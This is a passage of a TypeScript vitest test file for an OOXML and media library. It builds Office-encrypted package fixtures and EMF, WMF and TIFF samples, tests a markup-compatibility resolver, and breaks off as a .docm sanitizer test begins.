import { webcrypto } from "node:crypto";
import * as CFB from "cfb";
import * as fc from "fast-check";
import { gzipSync, unzlibSync, unzipSync, zipSync } from "fflate";
import UTIF from "utif2";
import { beforeAll, describe, expect, it } from "vitest";
import { PasswordRequiredError } from "../src/contracts/types";
import {
	assertNotEncrypted,
	decodeMetafileToSvg,
	decodeTiffPages,
	decryptOoxmlPackage,
	detectMisnamedRaster,
	detectOfficeEncryption,
	detectOoxmlEncryption,
	ensureBmpHeader,
	isBmpBuffer,
	isDibBuffer,
	isLegacySymbolFont,
	mapSymbolFontText,
	normalizeSymbolFontsInXml,
	parseEmfHeaderDimensions,
	parseWmfHeaderDimensions,
	preprocessOoxmlPackage,
	resolveMceDocument,
	resolveMceXml,
	rgbaToPngBytes,
	sanitizeSvgWithReport,
	sha1Sync,
	sha256Sync,
	tiffFirstPageToPng,
	tryDecodeEmfPlusImage,
	tryRenderCompositeEmfPlusSvg,
	tryRenderExtendedGdiEmf,
} from "../src/core/media";

const utf8Encoder = new TextEncoder();
const utf8Decoder = new TextDecoder("utf-8");

beforeAll(() => {
	if (typeof crypto !== "undefined" && !crypto.subtle) {
		Object.defineProperty(crypto, "subtle", {
			value: webcrypto.subtle,
			configurable: true,
		});
	}
});

function toArrayBuffer(bytes: Uint8Array): ArrayBuffer {
	const copy = new ArrayBuffer(bytes.byteLength);
	new Uint8Array(copy).set(bytes);
	return copy;
}

function concatBytes(...chunks: readonly Uint8Array[]): Uint8Array {
	let total = 0;
	for (const chunk of chunks) {
		total += chunk.byteLength;
	}
	const out = new Uint8Array(total);
	let offset = 0;
	for (const chunk of chunks) {
		out.set(chunk, offset);
		offset += chunk.byteLength;
	}
	return out;
}

function bytesToBase64(bytes: Uint8Array): string {
	let binary = "";
	for (let i = 0; i < bytes.byteLength; i++) {
		binary += String.fromCharCode(bytes[i] ?? 0);
	}
	return btoa(binary);
}

function encodeUtf16Le(text: string): Uint8Array {
	const out = new Uint8Array(text.length * 2);
	for (let i = 0; i < text.length; i++) {
		const code = text.charCodeAt(i);
		out[i * 2] = code & 0xff;
		out[i * 2 + 1] = (code >>> 8) & 0xff;
	}
	return out;
}

function resizeBytes(src: Uint8Array, size: number, padByte: number): Uint8Array {
	const out = new Uint8Array(size);
	if (src.byteLength >= size) {
		out.set(src.subarray(0, size), 0);
	} else {
		out.set(src, 0);
		out.fill(padByte, src.byteLength);
	}
	return out;
}

function padToMultipleOf16(bytes: Uint8Array): Uint8Array {
	const rem = bytes.byteLength % 16;
	if (rem === 0) {
		return bytes;
	}
	const padded = new Uint8Array(bytes.byteLength + (16 - rem));
	padded.set(bytes, 0);
	return padded;
}

async function aesCbcEncryptNoPad(
	rawKey: Uint8Array,
	iv: Uint8Array,
	plaintext: Uint8Array
): Promise<Uint8Array> {
	const padded = padToMultipleOf16(plaintext);
	const key = await crypto.subtle.importKey(
		"raw",
		toArrayBuffer(rawKey),
		{ name: "AES-CBC" },
		false,
		["encrypt"]
	);
	const full = new Uint8Array(
		await crypto.subtle.encrypt(
			{ name: "AES-CBC", iv: toArrayBuffer(iv) },
			key,
			toArrayBuffer(padded)
		)
	);
	// Web Crypto appends a full 16-byte PKCS#7 block when input is already block-aligned.
	return full.subarray(0, padded.byteLength);
}

async function aesEcbEncryptNoPad(rawKey: Uint8Array, plaintext: Uint8Array): Promise<Uint8Array> {
	const padded = padToMultipleOf16(plaintext);
	const key = await crypto.subtle.importKey(
		"raw",
		toArrayBuffer(rawKey),
		{ name: "AES-CBC" },
		false,
		["encrypt"]
	);
	const zeroIv = new ArrayBuffer(16);
	const output = new Uint8Array(padded.byteLength);
	for (let offset = 0; offset < padded.byteLength; offset += 16) {
		const block = padded.subarray(offset, offset + 16);
		const enc = new Uint8Array(
			await crypto.subtle.encrypt(
				{ name: "AES-CBC", iv: zeroIv },
				key,
				toArrayBuffer(block)
			)
		);
		output.set(enc.subarray(0, 16), offset);
	}
	return output;
}

async function buildAgileEncryptedCfb(
	zipBytes: Uint8Array,
	password: string,
	options?: {
		spinCount?: number;
		hashAlg?: "SHA-256" | "SHA-512";
		keyBits?: 128 | 256;
	}
): Promise<Uint8Array> {
	const spinCount = options?.spinCount ?? 200;
	const hashAlg = options?.hashAlg ?? "SHA-512";
	const hashNameXml = hashAlg === "SHA-256" ? "SHA256" : "SHA512";
	const hashSize = hashAlg === "SHA-256" ? 32 : 64;
	const keyBits = options?.keyBits ?? 256;
	const keyBytesLen = keyBits / 8;
	const blockSize = 16;

	const pkgSalt = new Uint8Array([
		1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16,
	]);
	const keyEncSalt = new Uint8Array([
		21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36,
	]);
	const secretKey = new Uint8Array(keyBytesLen);
	for (let i = 0; i < keyBytesLen; i++) {
		secretKey[i] = (i * 7 + 13) & 0xff;
	}
	const verifierInput = new Uint8Array([
		41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56,
	]);
	const verifierHash = new Uint8Array(
		await crypto.subtle.digest(hashAlg, toArrayBuffer(verifierInput))
	);

	// Derive Agile password hash
	const pwBytes = encodeUtf16Le(password);
	let pwHash = new Uint8Array(
		await crypto.subtle.digest(hashAlg, toArrayBuffer(concatBytes(keyEncSalt, pwBytes)))
	);
	const iterBuf = new Uint8Array(4 + pwHash.byteLength);
	const iterView = new DataView(iterBuf.buffer);
	for (let i = 0; i < spinCount; i++) {
		iterView.setUint32(0, i, true);
		iterBuf.set(pwHash, 4);
		pwHash = new Uint8Array(await crypto.subtle.digest(hashAlg, toArrayBuffer(iterBuf)));
	}

	const deriveBlockKey = async (blk: Uint8Array): Promise<Uint8Array> => {
		const h = new Uint8Array(
			await crypto.subtle.digest(hashAlg, toArrayBuffer(concatBytes(pwHash, blk)))
		);
		return resizeBytes(h, keyBytesLen, 0x36);
	};

	const kVerifierInput = await deriveBlockKey(
		new Uint8Array([0xfe, 0xa7, 0xd2, 0x76, 0x3b, 0x4b, 0x9e, 0x79])
	);
	const kVerifierValue = await deriveBlockKey(
		new Uint8Array([0xd7, 0xaa, 0x0f, 0x6d, 0x30, 0x61, 0x34, 0x4e])
	);
	const kKeyValue = await deriveBlockKey(
		new Uint8Array([0x14, 0x6e, 0x0b, 0xe7, 0xab, 0xac, 0xd0, 0xd6])
	);

	const encVerifierInput = await aesCbcEncryptNoPad(kVerifierInput, keyEncSalt, verifierInput);
	const encVerifierValue = await aesCbcEncryptNoPad(kVerifierValue, keyEncSalt, verifierHash);
	const encKeyValue = await aesCbcEncryptNoPad(kKeyValue, keyEncSalt, secretKey);

	// Encrypt zip payload in 4096-byte segments
	const encryptedSegments: Uint8Array[] = [];
	const ivInput = new Uint8Array(pkgSalt.byteLength + 4);
	ivInput.set(pkgSalt, 0);
	const ivView = new DataView(ivInput.buffer);

	let segIndex = 0;
	for (let offset = 0; offset < zipBytes.byteLength; offset += 4096) {
		const slice = zipBytes.subarray(offset, Math.min(offset + 4096, zipBytes.byteLength));
		ivView.setUint32(pkgSalt.byteLength, segIndex, true);
		const segIvHash = new Uint8Array(
			await crypto.subtle.digest(hashAlg, toArrayBuffer(ivInput))
		);
		const segIv = resizeBytes(segIvHash, blockSize, 0x36);
		encryptedSegments.push(await aesCbcEncryptNoPad(secretKey, segIv, slice));
		segIndex++;
	}

	const sizeHeader = new Uint8Array(8);
	new DataView(sizeHeader.buffer).setUint32(0, zipBytes.byteLength >>> 0, true);
	const encryptedPackage = concatBytes(sizeHeader, ...encryptedSegments);

	const xml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<encryption xmlns="http://schemas.microsoft.com/office/2006/encryption" xmlns:p="http://schemas.microsoft.com/office/2006/keyEncryptor/password">
  <keyData saltSize="16" blockSize="16" keyBits="${keyBits}" hashSize="${hashSize}" cipherAlgorithm="AES" cipherChaining="ChainingModeCBC" hashAlgorithm="${hashNameXml}" saltValue="${bytesToBase64(pkgSalt)}"/>
  <keyEncryptors>
    <keyEncryptor uri="http://schemas.microsoft.com/office/2006/keyEncryptor/password">
      <p:encryptedKey spinCount="${spinCount}" saltSize="16" blockSize="16" keyBits="${keyBits}" hashSize="${hashSize}" cipherAlgorithm="AES" cipherChaining="ChainingModeCBC" hashAlgorithm="${hashNameXml}" saltValue="${bytesToBase64(keyEncSalt)}" encryptedVerifierHashInput="${bytesToBase64(encVerifierInput)}" encryptedVerifierHashValue="${bytesToBase64(encVerifierValue)}" encryptedKeyValue="${bytesToBase64(encKeyValue)}"/>
    </keyEncryptor>
  </keyEncryptors>
</encryption>`;

	const encInfoHeader = new Uint8Array(8);
	const hdrView = new DataView(encInfoHeader.buffer);
	hdrView.setUint16(0, 4, true); // versionMajor
	hdrView.setUint16(2, 4, true); // versionMinor
	hdrView.setUint32(4, 0x40, true); // flags
	const encryptionInfo = concatBytes(encInfoHeader, utf8Encoder.encode(xml));

	const container = CFB.utils.cfb_new();
	CFB.utils.cfb_add(container, "/EncryptionInfo", encryptionInfo);
	CFB.utils.cfb_add(container, "/EncryptedPackage", encryptedPackage);
	return Uint8Array.from(CFB.write(container, { type: "array" }) as number[]);
}

async function buildStandardEncryptedCfb(
	zipBytes: Uint8Array,
	password: string
): Promise<Uint8Array> {
	const salt = new Uint8Array([
		101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116,
	]);
	const pwBytes = encodeUtf16Le(password);
	let hash = new Uint8Array(
		await crypto.subtle.digest("SHA-1", toArrayBuffer(concatBytes(salt, pwBytes)))
	);
	const iterBuf = new Uint8Array(4 + hash.byteLength);
	const iterView = new DataView(iterBuf.buffer);
	for (let i = 0; i < 50_000; i++) {
		iterView.setUint32(0, i, true);
		iterBuf.set(hash, 4);
		hash = new Uint8Array(await crypto.subtle.digest("SHA-1", toArrayBuffer(iterBuf)));
	}
	const blockZero = new Uint8Array(4);
	const hFinal = new Uint8Array(
		await crypto.subtle.digest("SHA-1", toArrayBuffer(concatBytes(hash, blockZero)))
	);

	const buf1 = new Uint8Array(64).fill(0x36);
	const buf2 = new Uint8Array(64).fill(0x5c);
	for (let i = 0; i < hFinal.byteLength; i++) {
		buf1[i] = (buf1[i] ?? 0) ^ (hFinal[i] ?? 0);
		buf2[i] = (buf2[i] ?? 0) ^ (hFinal[i] ?? 0);
	}
	const x1 = new Uint8Array(await crypto.subtle.digest("SHA-1", toArrayBuffer(buf1)));
	const x2 = new Uint8Array(await crypto.subtle.digest("SHA-1", toArrayBuffer(buf2)));
	const derivedKey = concatBytes(x1, x2).subarray(0, 16); // AES-128

	const verifier = new Uint8Array([
		11, 22, 33, 44, 55, 66, 77, 88, 99, 100, 111, 122, 133, 144, 155, 166,
	]);
	const verifierHash = new Uint8Array(
		await crypto.subtle.digest("SHA-1", toArrayBuffer(verifier))
	);
	const encryptedVerifier = await aesEcbEncryptNoPad(derivedKey, verifier);
	const encryptedVerifierHash = await aesEcbEncryptNoPad(derivedKey, verifierHash); // 32 bytes

	// Build binary EncryptionInfo (version 4.2, AES-128 + SHA-1)
	const cspName = encodeUtf16Le("Microsoft Enhanced RSA and AES Cryptographic Provider\0");
	const headerSize = 32 + cspName.byteLength;
	const encInfo = new Uint8Array(12 + headerSize + 72);
	const view = new DataView(encInfo.buffer);
	view.setUint16(0, 4, true); // versionMajor
	view.setUint16(2, 2, true); // versionMinor
	view.setUint32(4, 0x24, true); // fCryptoAPI | fAES
	view.setUint32(8, headerSize, true);

	// EncryptionHeader at offset 12
	view.setUint32(12, 0x24, true); // flags
	view.setUint32(16, 0, true); // sizeExtra
	view.setUint32(20, 0x0000660e, true); // CALG_AES_128
	view.setUint32(24, 0x00008004, true); // CALG_SHA1
	view.setUint32(28, 128, true); // keySize
	view.setUint32(32, 0x00000018, true); // PROV_RSA_AES
	encInfo.set(cspName, 44);

	// EncryptionVerifier at offset 12 + headerSize
	const vOff = 12 + headerSize;
	view.setUint32(vOff, 16, true); // saltSize
	encInfo.set(salt, vOff + 4);
	encInfo.set(encryptedVerifier, vOff + 20);
	view.setUint32(vOff + 36, 20, true); // verifierHashSize
	encInfo.set(encryptedVerifierHash.subarray(0, 32), vOff + 40);

	// Encrypt package with AES-ECB
	const sizeHeader = new Uint8Array(8);
	new DataView(sizeHeader.buffer).setUint32(0, zipBytes.byteLength >>> 0, true);
	const cipherPayload = await aesEcbEncryptNoPad(derivedKey, zipBytes);
	const encryptedPackage = concatBytes(sizeHeader, cipherPayload);

	const container = CFB.utils.cfb_new();
	CFB.utils.cfb_add(container, "/EncryptionInfo", encInfo);
	CFB.utils.cfb_add(container, "/EncryptedPackage", encryptedPackage);
	return Uint8Array.from(CFB.write(container, { type: "array" }) as number[]);
}

function buildMinimalValidEmf(
	boundsW: number,
	boundsH: number,
	frameMm100W: number,
	frameMm100H: number
): Uint8Array {
	const headerSize = 88;
	const rectRecSize = 24;
	const eofRecSize = 20;
	const totalBytes = headerSize + rectRecSize + eofRecSize;
	const buf = new Uint8Array(totalBytes);
	const view = new DataView(buf.buffer);

	// EMR_HEADER (type 1, size 88)
	view.setUint32(0, 0x00000001, true);
	view.setUint32(4, headerSize, true);
	// rclBounds (left, top, right, bottom)
	view.setInt32(8, 0, true);
	view.setInt32(12, 0, true);
	view.setInt32(16, boundsW, true);
	view.setInt32(20, boundsH, true);
	// rclFrame (0.01 mm units)
	view.setInt32(24, 0, true);
	view.setInt32(28, 0, true);
	view.setInt32(32, frameMm100W, true);
	view.setInt32(36, frameMm100H, true);
	// dSignature (" EMF" = 0x464D4520)
	view.setUint32(40, 0x464d4520, true);
	// nVersion
	view.setUint32(44, 0x00010000, true);
	// nBytes
	view.setUint32(48, totalBytes, true);
	// nRecords (header + rectangle + eof)
	view.setUint32(52, 3, true);
	// nHandles
	view.setUint16(56, 1, true);
	// sReserved
	view.setUint16(58, 0, true);
	// nDescription, offDescription, nPalEntries
	view.setUint32(60, 0, true);
	view.setUint32(64, 0, true);
	view.setUint32(68, 0, true);
	// szlDevice (pixels)
	view.setInt32(72, 1024, true);
	view.setInt32(76, 768, true);
	// szlMillimeters
	view.setInt32(80, 320, true);
	view.setInt32(84, 240, true);

	// EMR_RECTANGLE (type 43, size 24)
	const rectOff = headerSize;
	view.setUint32(rectOff, 43, true);
	view.setUint32(rectOff + 4, rectRecSize, true);
	view.setInt32(rectOff + 8, 10, true);
	view.setInt32(rectOff + 12, 10, true);
	view.setInt32(rectOff + 16, Math.max(20, boundsW - 10), true);
	view.setInt32(rectOff + 20, Math.max(20, boundsH - 10), true);

	// EMR_EOF (type 14, size 20)
	const eofOff = rectOff + rectRecSize;
	view.setUint32(eofOff, 14, true);
	view.setUint32(eofOff + 4, eofRecSize, true);
	view.setUint32(eofOff + 8, 0, true); // nPalEntries
	view.setUint32(eofOff + 12, 16, true); // offPalEntries
	view.setUint32(eofOff + 16, eofRecSize, true); // nSizeLast

	return buf;
}

function buildMinimalValidPlaceableWmf(
	logicalW: number,
	logicalH: number,
	unitsPerInch: number
): Uint8Array {
	const placeableSize = 22;
	const stdHeaderSize = 18;
	const setWindowOrgSize = 10; // 5 words
	const setWindowExtSize = 10; // 5 words
	const rectRecSize = 14; // 7 words
	const eofSize = 6; // 3 words
	const wmfBodyBytes = stdHeaderSize + setWindowOrgSize + setWindowExtSize + rectRecSize + eofSize;
	const totalBytes = placeableSize + wmfBodyBytes;
	const buf = new Uint8Array(totalBytes);
	const view = new DataView(buf.buffer);

	// Aldus Placeable Metafile Header
	view.setUint32(0, 0x9ac6cdd7, true);
	view.setUint16(4, 0, true); // hmf
	view.setInt16(6, 0, true); // left
	view.setInt16(8, 0, true); // top
	view.setInt16(10, logicalW, true); // right
	view.setInt16(12, logicalH, true); // bottom
	view.setUint16(14, unitsPerInch, true); // inch
	view.setUint32(16, 0, true); // reserved
	let checksum = 0;
	for (let i = 0; i < 20; i += 2) {
		checksum ^= view.getUint16(i, true);
	}
	view.setUint16(20, checksum, true);

	// Standard WMF Header at offset 22
	let off = placeableSize;
	view.setUint16(off, 1, true); // mtType = MEMORYMETAFILE
	view.setUint16(off + 2, 9, true); // mtHeaderSize (words)
	view.setUint16(off + 4, 0x0300, true); // mtVersion
	view.setUint32(off + 6, wmfBodyBytes / 2, true); // mtSize (words)
	view.setUint16(off + 10, 0, true); // mtNoObjects
	view.setUint32(off + 12, rectRecSize / 2, true); // mtMaxRecord (words)
	view.setUint16(off + 16, 0, true); // mtNoParameters
	off += stdHeaderSize;

	// META_SETWINDOWORG (0x020B), 5 words: size=5, fn=0x020B, y=0, x=0
	view.setUint32(off, 5, true);
	view.setUint16(off + 4, 0x020b, true);
	view.setInt16(off + 6, 0, true);
	view.setInt16(off + 8, 0, true);
	off += setWindowOrgSize;

	// META_SETWINDOWEXT (0x020C), 5 words: size=5, fn=0x020C, y=logicalH, x=logicalW
	view.setUint32(off, 5, true);
	view.setUint16(off + 4, 0x020c, true);
	view.setInt16(off + 6, logicalH, true);
	view.setInt16(off + 8, logicalW, true);
	off += setWindowExtSize;

	// META_RECTANGLE (0x041B), 7 words: size=7, fn=0x041B, bottom, right, top, left
	view.setUint32(off, 7, true);
	view.setUint16(off + 4, 0x041b, true);
	view.setInt16(off + 6, logicalH - 10, true);
	view.setInt16(off + 8, logicalW - 10, true);
	view.setInt16(off + 10, 10, true);
	view.setInt16(off + 12, 10, true);
	off += rectRecSize;

	// META_EOF (0x0000), 3 words
	view.setUint32(off, 3, true);
	view.setUint16(off + 4, 0x0000, true);

	return buf;
}

function buildMultiPageTiff(
	pages: ReadonlyArray<{ width: number; height: number; rgba: Uint8Array }>
): Uint8Array {
	const pixelOffsetBase = 4096;
	let currentPixelOffset = pixelOffsetBase;
	const ifds: Record<string, unknown>[] = [];
	const pixelChunks: Uint8Array[] = [];

	for (const page of pages) {
		const byteCount = page.width * page.height * 4;
		ifds.push({
			t256: [page.width],
			t257: [page.height],
			t258: [8, 8, 8, 8],
			t259: [1],
			t262: [2],
			t273: [currentPixelOffset],
			t277: [4],
			t278: [page.height],
			t279: [byteCount],
			t282: [[150, 1]],
			t283: [[150, 1]],
			t284: [1],
			t296: [2],
			t338: [1],
		});
		pixelChunks.push(page.rgba);
		currentPixelOffset += byteCount;
	}

	const headerBytes = new Uint8Array(UTIF.encode(ifds));
	const total = new Uint8Array(currentPixelOffset);
	total.set(headerBytes, 0);

	let offset = pixelOffsetBase;
	for (const chunk of pixelChunks) {
		total.set(chunk, offset);
		offset += chunk.byteLength;
	}
	return total;
}

function buildRawDibInfoHeader(
	width: number,
	height: number,
	bitCount: number,
	paletteEntries: number
): Uint8Array {
	const headerSize = 40;
	const paletteBytes = paletteEntries * 4;
	const rowStride = Math.floor((bitCount * width + 31) / 32) * 4;
	const pixelBytes = rowStride * height;
	const dib = new Uint8Array(headerSize + paletteBytes + pixelBytes);
	const view = new DataView(dib.buffer);

	view.setUint32(0, headerSize, true);
	view.setInt32(4, width, true);
	view.setInt32(8, height, true);
	view.setUint16(12, 1, true); // planes
	view.setUint16(14, bitCount, true);
	view.setUint32(16, 0, true); // BI_RGB
	view.setUint32(20, pixelBytes, true);
	view.setUint32(32, paletteEntries, true);

	return dib;
}

function pad4(bytes: Uint8Array): Uint8Array {
	const rem = bytes.byteLength % 4;
	if (rem === 0) {
		return bytes;
	}
	const out = new Uint8Array(bytes.byteLength + (4 - rem));
	out.set(bytes, 0);
	return out;
}

function buildEmfFromRecords(
	boundsW: number,
	boundsH: number,
	frameMm100W: number,
	frameMm100H: number,
	records: readonly Uint8Array[],
	options?: { devCx?: number; devCy?: number; mmCx?: number; mmCy?: number }
): Uint8Array {
	const headerSize = 88;
	const eofSize = 20;
	let bodyBytes = 0;
	for (const rec of records) {
		bodyBytes += rec.byteLength;
	}
	const totalBytes = headerSize + bodyBytes + eofSize;

	const header = new Uint8Array(headerSize);
	const hv = new DataView(header.buffer);
	hv.setUint32(0, 1, true); // EMR_HEADER
	hv.setUint32(4, headerSize, true);
	hv.setInt32(8, 0, true);
	hv.setInt32(12, 0, true);
	hv.setInt32(16, boundsW, true);
	hv.setInt32(20, boundsH, true);
	hv.setInt32(24, 0, true);
	hv.setInt32(28, 0, true);
	hv.setInt32(32, frameMm100W, true);
	hv.setInt32(36, frameMm100H, true);
	hv.setUint32(40, 0x464d4520, true); // " EMF"
	hv.setUint32(44, 0x00010000, true);
	hv.setUint32(48, totalBytes, true);
	hv.setUint32(52, records.length + 2, true);
	hv.setUint16(56, 16, true);
	hv.setInt32(72, options?.devCx ?? 1920, true);
	hv.setInt32(76, options?.devCy ?? 1080, true);
	hv.setInt32(80, options?.mmCx ?? 508, true);
	hv.setInt32(84, options?.mmCy ?? 286, true);

	const eof = new Uint8Array(eofSize);
	const ev = new DataView(eof.buffer);
	ev.setUint32(0, 14, true); // EMR_EOF
	ev.setUint32(4, eofSize, true);
	ev.setUint32(8, 0, true);
	ev.setUint32(12, 16, true);
	ev.setUint32(16, eofSize, true);

	return concatBytes(header, ...records, eof);
}

function buildEmrCommentEmfPlus(emfPlusRecords: readonly Uint8Array[]): Uint8Array {
	const payload = concatBytes(...emfPlusRecords);
	const dataSize = 4 + payload.byteLength;
	const paddedDataLen = Math.ceil(dataSize / 4) * 4;
	const recSize = 12 + paddedDataLen;
	const rec = new Uint8Array(recSize);
	const v = new DataView(rec.buffer);
	v.setUint32(0, 70, true); // EMR_COMMENT
	v.setUint32(4, recSize, true);
	v.setUint32(8, dataSize, true);
	v.setUint32(12, 0x2b464d45, true); // "EMF+"
	rec.set(payload, 16);
	return rec;
}

function buildEmfPlusRecord(type: number, flags: number, data: Uint8Array): Uint8Array {
	const padded = pad4(data);
	const size = 12 + padded.byteLength;
	const rec = new Uint8Array(size);
	const v = new DataView(rec.buffer);
	v.setUint16(0, type, true);
	v.setUint16(2, flags, true);
	v.setUint32(4, size, true);
	v.setUint32(8, data.byteLength, true);
	rec.set(data, 12);
	return rec;
}

function buildEmfPlusBitmapObjectData(
	width: number,
	height: number,
	stride: number,
	pixelFormat: number,
	bitmapType: number,
	payload: Uint8Array
): Uint8Array {
	const hdr = new Uint8Array(28);
	const v = new DataView(hdr.buffer);
	v.setUint32(0, 0xdbc01002, true); // version
	v.setUint32(4, 1, true); // ImageDataTypeBitmap
	v.setInt32(8, width, true);
	v.setInt32(12, height, true);
	v.setInt32(16, stride, true);
	v.setUint32(20, pixelFormat, true);
	v.setUint32(24, bitmapType, true);
	return concatBytes(hdr, payload);
}

function base64ToUint8(b64: string): Uint8Array {
	const binary = atob(b64);
	const out = new Uint8Array(binary.length);
	for (let i = 0; i < binary.length; i++) {
		out[i] = binary.charCodeAt(i) & 0xff;
	}
	return out;
}

function decodePngRgbaPixels(pngBytes: Uint8Array): { width: number; height: number; rgba: Uint8Array } {
	const view = new DataView(pngBytes.buffer, pngBytes.byteOffset, pngBytes.byteLength);
	const width = view.getUint32(16, false);
	const height = view.getUint32(20, false);
	const idatOffset = 8 + (12 + 13);
	const idatLen = view.getUint32(idatOffset, false);
	const compressed = pngBytes.subarray(idatOffset + 8, idatOffset + 8 + idatLen);
	const scanlines = unzlibSync(compressed);
	const rowBytes = width * 4;
	const rgba = new Uint8Array(rowBytes * height);
	for (let y = 0; y < height; y++) {
		rgba.set(scanlines.subarray(y * (rowBytes + 1) + 1, (y + 1) * (rowBytes + 1)), y * rowBytes);
	}
	return { width, height, rgba };
}

describe("MCE Compatibility Resolver (ISO/IEC 29500-3)", () => {
	it("keeps supported a14 PowerPoint equation Choice with namespaces intact", () => {
		const pptSlideXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006">
  <p:cSld>
    <p:spTree>
      <p:sp>
        <p:txBody>
          <a:p>
            <mc:AlternateContent xmlns:a14="http://schemas.microsoft.com/office/drawing/2010/main">
              <mc:Choice Requires="a14" xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math">
                <a14:m>
                  <m:oMath>
                    <m:r><m:t>E=mc^2</m:t></m:r>
                  </m:oMath>
                </a14:m>
              </mc:Choice>
              <mc:Fallback>
                <a:r><a:t>fallback-equation</a:t></a:r>
              </mc:Fallback>
            </mc:AlternateContent>
          </a:p>
        </p:txBody>
      </p:sp>
    </p:spTree>
  </p:cSld>
</p:sld>`;

		const resolved = resolveMceXml(pptSlideXml);
		expect(resolved).not.toContain("AlternateContent");
		expect(resolved).not.toContain("fallback-equation");
		expect(resolved).toContain("E=mc^2");
		expect(resolved).toContain("http://schemas.microsoft.com/office/drawing/2010/main");
		expect(resolved).toContain("http://schemas.openxmlformats.org/officeDocument/2006/math");

		const reparsed = new DOMParser().parseFromString(resolved, "application/xml");
		expect(reparsed.getElementsByTagName("parsererror")).toHaveLength(0);
		const mathElements = reparsed.getElementsByTagNameNS(
			"http://schemas.openxmlformats.org/officeDocument/2006/math",
			"oMath"
		);
		expect(mathElements).toHaveLength(1);
		expect(mathElements[0]?.textContent?.trim()).toBe("E=mc^2");
	});

	it("falls back to mc:Fallback when Choice requires an unknown prefix (xyz99)", () => {
		const xml = `<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006">
  <w:body>
    <mc:AlternateContent xmlns:xyz99="http://example.invalid/unsupported/2099">
      <mc:Choice Requires="xyz99">
        <xyz99:futureWidget/>
      </mc:Choice>
      <mc:Fallback xmlns:v="urn:schemas-microsoft-com:vml">
        <v:shape id="fallback-shape">Safe Fallback</v:shape>
      </mc:Fallback>
    </mc:AlternateContent>
  </w:body>
</w:document>`;

		const resolved = resolveMceXml(xml);
		expect(resolved).not.toContain("AlternateContent");
		expect(resolved).not.toContain("futureWidget");
		expect(resolved).toContain("Safe Fallback");
		expect(resolved).toContain('xmlns:v="urn:schemas-microsoft-com:vml"');

		const reparsed = new DOMParser().parseFromString(resolved, "application/xml");
		expect(reparsed.getElementsByTagName("parsererror")).toHaveLength(0);
		expect(reparsed.getElementsByTagNameNS("urn:schemas-microsoft-com:vml", "shape")).toHaveLength(1);
	});

	it("resolves nested mc:AlternateContent inside-out and preserves all namespace declarations", () => {
		const nestedXml = `<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006">
  <w:body>
    <mc:AlternateContent xmlns:wps="http://schemas.microsoft.com/office/word/2010/wordprocessingShape">
      <mc:Choice Requires="wps" xmlns:a14="http://schemas.microsoft.com/office/drawing/2010/main">
        <wps:wsp>
          <mc:AlternateContent xmlns:xyz99="http://example.invalid/xyz99">
            <mc:Choice Requires="xyz99">
              <xyz99:skipMe/>
            </mc:Choice>
            <mc:Choice Requires="a14" xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math">
              <a14:m><m:oMath><m:r><m:t>x^2+y^2=z^2</m:t></m:r></m:oMath></a14:m>
            </mc:Choice>
            <mc:Fallback>
              <w:t>inner-fallback</w:t>
            </mc:Fallback>
          </mc:AlternateContent>
        </wps:wsp>
      </mc:Choice>
      <mc:Fallback>
        <w:t>outer-fallback</w:t>
      </mc:Fallback>
    </mc:AlternateContent>
  </w:body>
</w:document>`;

		const doc = new DOMParser().parseFromString(nestedXml, "application/xml");
		const resolvedCount = resolveMceDocument(doc);
		expect(resolvedCount).toBe(2);

		const serialized = new XMLSerializer().serializeToString(doc);
		expect(serialized).not.toContain("AlternateContent");
		expect(serialized).not.toContain("skipMe");
		expect(serialized).not.toContain("inner-fallback");
		expect(serialized).not.toContain("outer-fallback");
		expect(serialized).toContain("x^2+y^2=z^2");

		const reparsed = new DOMParser().parseFromString(serialized, "application/xml");
		expect(reparsed.getElementsByTagName("parsererror")).toHaveLength(0);
		expect(
			reparsed.getElementsByTagNameNS(
				"http://schemas.microsoft.com/office/word/2010/wordprocessingShape",
				"wsp"
			)
		).toHaveLength(1);
		expect(
			reparsed.getElementsByTagNameNS(
				"http://schemas.openxmlformats.org/officeDocument/2006/math",
				"oMath"
			)
		).toHaveLength(1);
	});

	it("evaluates multi-prefix Requires lists and custom MCE namespace prefixes strictly", () => {
		const xml = `<root xmlns:compat="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:a14="http://schemas.microsoft.com/office/drawing/2010/main" xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math" xmlns:xyz99="http://example.invalid/xyz">
  <compat:AlternateContent>
    <compat:Choice Requires="a14 xyz99"><bad/></compat:Choice>
    <compat:Choice Requires="a14 m"><good>both-supported</good></compat:Choice>
    <compat:Fallback><fallback/></compat:Fallback>
  </compat:AlternateContent>
  <compat:AlternateContent>
    <compat:Choice Requires="xyz99"><dropped/></compat:Choice>
  </compat:AlternateContent>
</root>`;

		const resolved = resolveMceXml(xml);
		expect(resolved).toContain("<good>both-supported</good>");
		expect(resolved).not.toContain("<bad");
		expect(resolved).not.toContain("<fallback");
		expect(resolved).not.toContain("<dropped");
		expect(resolved).not.toContain("AlternateContent");
	});
});

describe("OOXML Security Sanitizer & Package Preprocessor", () => {
	it.each(["UTF-8", "UTF-16LE", "UTF-16BE"])("preprocesses a .docm package with %s XML parts", async (encoding) => {
		const encodePart = (xml: string): Uint8Array => {
			if (encoding === "UTF-8") {
				return utf8Encoder.encode(xml);
			}
			const bytes = Buffer.from("\uFEFF" + xml.replace("UTF-8", "UTF-16"), "utf16le");
			return encoding === "UTF-16BE" ? bytes.swap16() : bytes;
		};
